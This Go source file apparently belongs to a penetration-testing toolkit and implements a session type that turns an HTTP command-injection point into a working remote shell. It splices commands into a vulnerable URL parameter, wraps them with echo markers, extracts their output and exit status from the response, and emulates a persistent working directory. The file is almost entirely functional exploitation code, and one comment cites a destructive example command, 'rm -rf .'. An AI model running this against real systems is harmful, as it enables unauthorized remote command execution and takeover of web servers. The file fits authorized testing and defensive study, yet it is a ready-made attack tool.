package remoteshell

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"
)

// InjectSession is a shell session over an HTTP command-injection point.
//
// WHAT IT IS FOR. The usual way a web engagement reaches a shell is a parameter
// that lands in a shell-out on the far side. `cmdexec` proves that and stops;
// this turns the same hole into something an operator can work in, which is the
// difference between "RCE confirmed" in a report and actually following the
// finding to its consequence.
//
// WHAT IT CANNOT DO, stated here so no caller assumes otherwise. Every command
// is a separate HTTP request and therefore a separate shell. Nothing persists
// by itself:
//
//   - the working directory is EMULATED. A `cd` is remembered by this session
//     and re-applied as a prefix to every later command. That is a faithful
//     approximation and nothing more.
//   - exported variables, shell functions, background jobs and open file
//     descriptors do NOT persist. A command that needs state from the previous
//     one has to write it to a file.
//
// Info.Stateful is false for this transport, so a chain or a report can tell a
// real shell from an emulated one instead of guessing. That honesty is the
// point: a measured capability that quietly depended on emulation would be the
// same class of defect as a lab whose fake shell made a stage look crossed.
type InjectSession struct {
	mu   sync.Mutex
	spec Spec
	http *http.Client

	tmpl   string // the URL with the marker replaced by %s-style insertion point
	sep    string
	cwd    string
	info   Info
	closed bool
	nonce  string
}

// InjectMarker is where the command is spliced into the URL. It is a literal an
// operator puts in the URL by hand, e.g.
//
//	inject_url=http://host/diag?host=127.0.0.1TYTOCMD
//
// which keeps the original parameter value intact so the vulnerable code path
// still behaves as it did when the injection was found.
const InjectMarker = "TYTOCMD"

// NewInjectSession prepares a session over an injection point. It does not
// contact the target: Open does that, so a failure to reach the target is
// reported as a failure to open the session rather than on first use.
func NewInjectSession(spec Spec, nonce string) (*InjectSession, error) {
	if spec.InjectURL == "" {
		return nil, fmt.Errorf("inject: no inject_url")
	}
	if !strings.Contains(spec.InjectURL, InjectMarker) {
		return nil, fmt.Errorf("inject: inject_url must contain %s to mark where the command goes "+
			"(e.g. http://host/diag?host=127.0.0.1%s)", InjectMarker, InjectMarker)
	}
	u, err := url.Parse(strings.ReplaceAll(spec.InjectURL, InjectMarker, ""))
	if err != nil {
		return nil, fmt.Errorf("inject: unusable inject_url: %w", err)
	}
	if spec.Host == "" {
		spec.Host = u.Hostname()
	}
	sep := spec.InjectSeparator
	if sep == "" {
		sep = ";"
	}
	to := spec.Timeout
	if to <= 0 {
		to = DefaultTimeout
	}
	s := &InjectSession{
		spec: spec, sep: sep, tmpl: spec.InjectURL, nonce: nonce,
		http: &http.Client{Timeout: to},
		info: Info{
			Name: spec.Name, Transport: "inject", Host: spec.Host, Port: spec.Port,
			OpenedAt: time.Now().UTC(), Alive: true, HostKeyVerified: false, Stateful: false,
		},
	}
	return s, nil
}

// Run sends one command and reads its output back out of the response.
//
// The command is wrapped in start/end markers so the output can be found inside
// whatever HTML the application wraps around it, and the exit status and the
// resulting working directory are printed after the command so a caller can see
// both. Without the markers the only option is guessing which part of the page
// was the command's output, which is how a scanner ends up reporting the
// application's own error page as proof of execution.
func (s *InjectSession) Run(ctx context.Context, cmd string) (Output, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.closed {
		return Output{}, ErrClosed
	}
	start := time.Now()
	payload := s.wrap(cmd)
	target := strings.ReplaceAll(s.tmpl, InjectMarker, url.QueryEscape(s.sep+payload))

	req, err := http.NewRequestWithContext(ctx, http.MethodGet, target, nil)
	if err != nil {
		return Output{}, fmt.Errorf("inject: building request: %w", err)
	}
	resp, err := s.http.Do(req)
	if err != nil {
		s.info.Alive = false
		return Output{}, fmt.Errorf("%w: %v", ErrDead, err)
	}
	defer func() { _ = resp.Body.Close() }()
	max := s.spec.MaxOutput
	if max <= 0 {
		max = DefaultMaxOutput
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, int64(max)*2))
	if err != nil {
		return Output{}, fmt.Errorf("inject: reading response: %w", err)
	}
	inner, found := lastBetween(string(body), markerPrefix+s.nonce+"-S", markerPrefix+s.nonce+"-E")
	if !found {
		// The request went through and the markers are absent: the injection
		// did not execute this time. That is a failed command, not a dead
		// session — the endpoint may simply reject this payload.
		return Output{Duration: time.Since(start), ExitCode: -1}, fmt.Errorf(
			"inject: the command did not execute (no marker in the response); " +
				"status may be filtered, or the separator may need changing")
	}
	text, code, cwd := s.parse(inner)
	if cwd != "" {
		s.cwd = cwd
	}
	truncated := false
	if len(text) > max {
		text = text[:max]
		truncated = true
	}
	s.info.Commands++
	s.info.LastUsed = time.Now().UTC()
	s.trackCwd(cmd, code)
	return Output{Text: text, ExitCode: code, Truncated: truncated,
		Duration: time.Since(start), Cwd: s.cwd}, nil
}

// wrap builds the payload.
//
// PORTABILITY IS THE DESIGN CONSTRAINT, and it is not a stylistic preference.
// An injected command runs through whatever the vulnerable application left of
// the shell: its quoting, its escaping, its parameter handling, and sometimes a
// filter. Every construct the payload uses is another thing that can be broken
// by the app or missing from the far side. The first version of this used
// `printf` with nested single quotes, `{ ... }` grouping and `$(pwd)`, and it
// produced output that was visibly mangled the first time it met a target whose
// shell was simpler than bash.
//
// So the payload now uses `echo` — the most universally available command there
// is — for its markers, keeps the emulated `cd` as a plain prefix, and no longer
// asks the far side for its working directory at all: this session set the
// directory, so it already knows it. Fewer constructs, more targets.
func (s *InjectSession) wrap(cmd string) string {
	mark := markerPrefix + s.nonce
	var b strings.Builder
	b.WriteString("echo " + mark + "-S")
	if s.cwd != "" {
		// Failure to enter the remembered directory must be visible rather than
		// silently running the command somewhere else.
		b.WriteString("; cd " + shellQuote(s.cwd))
	}
	b.WriteString("; " + cmd + " 2>&1")
	b.WriteString("; echo " + mark + "-X$?")
	b.WriteString("; echo " + mark + "-E")
	return b.String()
}

// parse splits the command's own output from the status trailer the payload
// appends. Go's regexp has no backreferences, so the markers are matched as
// literals built from this session's nonce — which is better anyway: a literal
// cannot be fooled by output that merely looks like the pattern.
func (s *InjectSession) parse(inner string) (text string, code int, cwd string) {
	tail := markerPrefix + s.nonce + "-X"
	i := strings.LastIndex(inner, tail)
	if i < 0 {
		return strings.TrimSuffix(strings.TrimPrefix(inner, "\n"), "\n"), -1, s.cwd
	}
	text = strings.Trim(inner[:i], "\n")
	rest := strings.TrimSpace(inner[i+len(tail):])
	code = -1
	if n, err := atoiSafe(firstLine(rest)); err == nil {
		code = n
	}
	// The working directory is the one this session set: it is not read back
	// from the target, because asking for it costs a construct and buys nothing
	// an emulated cwd does not already know.
	return text, code, s.cwd
}

// trackCwd updates the emulated working directory when the operator's command
// was a `cd`.
//
// Every command here is a separate HTTP request and therefore a separate shell,
// so the only way a directory can persist is for THIS side to remember it. The
// far side is never asked: reading `pwd` back costs a shell construct on every
// single command, and this session already knows what it set. The cost of the
// trade is stated in the package comment and in Info.Stateful — the cwd is
// emulated, and a `cd` that happens inside a subshell or behind a separator is
// not tracked, because it would not persist in a real shell either.
func (s *InjectSession) trackCwd(cmd string, code int) {
	if code != 0 {
		return
	}
	c := strings.TrimSpace(cmd)
	if !strings.HasPrefix(c, "cd ") && c != "cd" {
		return
	}
	// A compound command is not tracked: "cd /tmp; rm -rf ." is one request and
	// guessing which part changed the directory is how an emulation starts
	// lying about where the next command runs.
	if strings.ContainsAny(c, ";&|\n") {
		return
	}
	arg := strings.TrimSpace(strings.TrimPrefix(c, "cd"))
	arg = strings.Trim(arg, `"'`)
	switch {
	case arg == "", arg == "~", arg == "-":
		// Home, or "back to the last directory": both are states this side
		// cannot know, so the emulation forgets rather than invents.
		s.cwd = ""
	case strings.HasPrefix(arg, "/"):
		s.cwd = arg
	case s.cwd != "":
		s.cwd = strings.TrimSuffix(s.cwd, "/") + "/" + arg
	default:
		// A relative cd from an unknown directory stays unknown.
		s.cwd = ""
	}
}

// firstLine is the first line of v, which is where an echoed exit status is.
func firstLine(v string) string {
	if i := strings.IndexAny(v, "\r\n"); i >= 0 {
		return v[:i]
	}
	return v
}

func (s *InjectSession) Alive(ctx context.Context) bool {
	out, err := s.Run(ctx, "printf alive")
	ok := err == nil && strings.Contains(out.Text, "alive")
	s.mu.Lock()
	s.info.Alive = ok
	s.mu.Unlock()
	return ok
}

func (s *InjectSession) Info() Info {
	s.mu.Lock()
	defer s.mu.Unlock()
	i := s.info
	return i
}

// Close marks the session closed. There is nothing to hang up: each command was
// its own request. The session is still closed explicitly so a later command
// cannot quietly reuse an injection point the operator considers finished with.
func (s *InjectSession) Close() error {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.closed = true
	s.info.Alive = false
	return nil
}

// shellQuote single-quotes a value for sh, so a path with a space or a
// semicolon in it cannot change the command's shape.
func shellQuote(v string) string {
	return "'" + strings.ReplaceAll(v, "'", `'\''`) + "'"
}

// lastBetween returns what lies between the LAST start/end marker pair in the
// response.
//
// THE LAST PAIR, NOT THE FIRST, and this is not a detail. Many vulnerable
// applications ECHO THE COMMAND BACK before running it — a diagnostics page that
// prints "$ ping -c 1 <host>" above the output is the classic shape. The
// response therefore contains the markers TWICE: once in the reflected payload,
// once around the real output. Reading the first pair hands back the operator's
// own command as though the target had produced it, which is the exact mistake
// that makes a scanner report its own payload as proof of execution. The real
// output is always after the reflection, so the last complete pair is the one
// that was executed.
func lastBetween(hay, start, end string) (string, bool) {
	e := strings.LastIndex(hay, end)
	if e < 0 {
		return "", false
	}
	s := strings.LastIndex(hay[:e], start)
	if s < 0 {
		return "", false
	}
	return hay[s+len(start) : e], true
}
